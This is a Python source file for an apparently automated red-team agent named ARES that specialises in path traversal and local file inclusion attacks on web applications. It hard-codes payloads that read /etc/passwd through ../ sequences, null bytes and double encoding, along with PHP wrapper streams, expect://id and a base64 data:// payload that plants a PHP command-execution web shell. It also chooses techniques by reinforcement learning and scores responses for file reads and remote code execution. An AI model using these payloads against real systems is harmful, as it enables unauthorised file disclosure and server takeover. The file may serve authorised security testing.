"""ARES - Path Traversal Specialist
Specializes in reading files that should be off-limits using ../
sequences, null bytes, double encoding, and PHP wrapper streams.

State space: ~120 states (4 dimensions)
Action space: 12 techniques
"""

from __future__ import annotations

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)


class PathSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'path'
    SPECIALIST_NAME = 'Path Traversal'
    ATTACK_CLASS = 'path_traversal'

    AVAILABLE_ACTIONS = [
        'direct_traversal',     # ../../../etc/passwd
        'null_byte_traversal',  # ../../../etc/passwd%00
        'double_encode',        # %252e%252e%252f
        'php_filter_wrapper',   # php://filter/convert.base64-encode/resource=
        'php_input_wrapper',    # php://input (POST body = PHP code)
        'data_wrapper',         # data://text/plain;base64,
        'expect_wrapper',       # expect://id
        'log_poisoning_lfi',    # inject into log, include log file
        'proc_self_environ',    # /proc/self/environ
        'absolute_path',        # /etc/passwd directly
        'truncation_attack',    # long path to truncate extension
        'probe_depth',          # determine how many ../ needed
    ]

    SEED_PAYLOADS = [
        '../../../etc/passwd', '....//....//....//etc/passwd',
        '../../../etc/passwd%00', '..%2f..%2f..%2fetc/passwd',
        'php://filter/convert.base64-encode/resource=index',
        '/etc/passwd', '....\\....\\....\\etc\\passwd',
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'direct_traversal': '../../../etc/passwd',
        'null_byte_traversal': '../../../etc/passwd%00',
        'double_encode': '%252e%252e%252f%252e%252e%252f%252e%252e%252fetc/passwd',
        'php_filter_wrapper': 'php://filter/convert.base64-encode/resource=index',
        'php_input_wrapper': 'php://input',
        'data_wrapper': 'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==',
        'expect_wrapper': 'expect://id',
        'log_poisoning_lfi': '../../../var/log/apache2/access.log',
        'proc_self_environ': '/proc/self/environ',
        'absolute_path': '/etc/passwd',
        'truncation_attack': '../../../etc/passwd' + '/' * 200,
        'probe_depth': '../../../../../../../../../../etc/passwd',
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        depth = self.specialty_knowledge.get('traversal_depth', 'unk')
        wrapper = self._wrapper_support(ctx)
        filter_lvl = self._detect_filter_level()
        resp = self._last_response_type()
        return f'd{depth}_w{wrapper}_f{filter_lvl}_r{resp}'

    def _wrapper_support(self, ctx: AttackContext) -> str:
        if self.specialty_knowledge.get('php_wrappers'):
            return 'php'
        headers = ctx.headers or {}
        if 'php' in str(headers).lower() or 'x-powered-by' in str(headers).lower():
            return 'php'
        return 'none'

    def _detect_filter_level(self) -> str:
        blocked = self.specialty_knowledge.get('blocked_patterns', [])
        n = len(blocked)
        if n == 0: return 'none'
        if n <= 2: return 'basic'
        return 'heavy'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'rce'
        if last.fitness_score >= 0.5: return 'read'
        if last.fitness_score >= 0.2: return 'blk'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, '../../../etc/passwd')

        # Adjust traversal depth if known
        depth = self.specialty_knowledge.get('traversal_depth')
        if depth and isinstance(depth, int) and 'direct_traversal' in technique:
            base = '../' * depth + 'etc/passwd'

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'file'
        return Payload(
            type='path', technique=technique, raw=base,
            target=ctx.target, param_name=param,
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        result = SpecialistResult()

        # RCE via wrapper or log poisoning
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # /etc/passwd read
        if 'root:' in body and '/bin/' in body:
            result.fitness_score = 0.95
            result.reward = 9.0
            result.success = True
            result.learned_facts['file_read'] = True
            return result

        # Base64 encoded file content (PHP wrapper success)
        if body and len(body) > 50 and all(c in 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=\n\r' for c in body.strip()):
            result.fitness_score = 0.9
            result.reward = 8.0
            result.success = True
            result.learned_facts['php_wrappers'] = True
            return result

        # Partial path disclosure
        if any(w in body for w in ['/var/www', '/usr/local', '/home/', 'DocumentRoot']):
            result.fitness_score = 0.5
            result.reward = 2.0
            result.learned_facts['path_disclosed'] = True

        # Error leaking file structure
        if status == 500 or 'warning' in body.lower():
            result.fitness_score = 0.3
            result.reward = 0.5
            if 'failed to open stream' in body.lower():
                result.learned_facts['file_not_found'] = True

        # Blocked
        if any(w in body.lower() for w in ['blocked', 'forbidden', 'directory traversal']):
            result.fitness_score = 0.15
            result.reward = -0.5

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
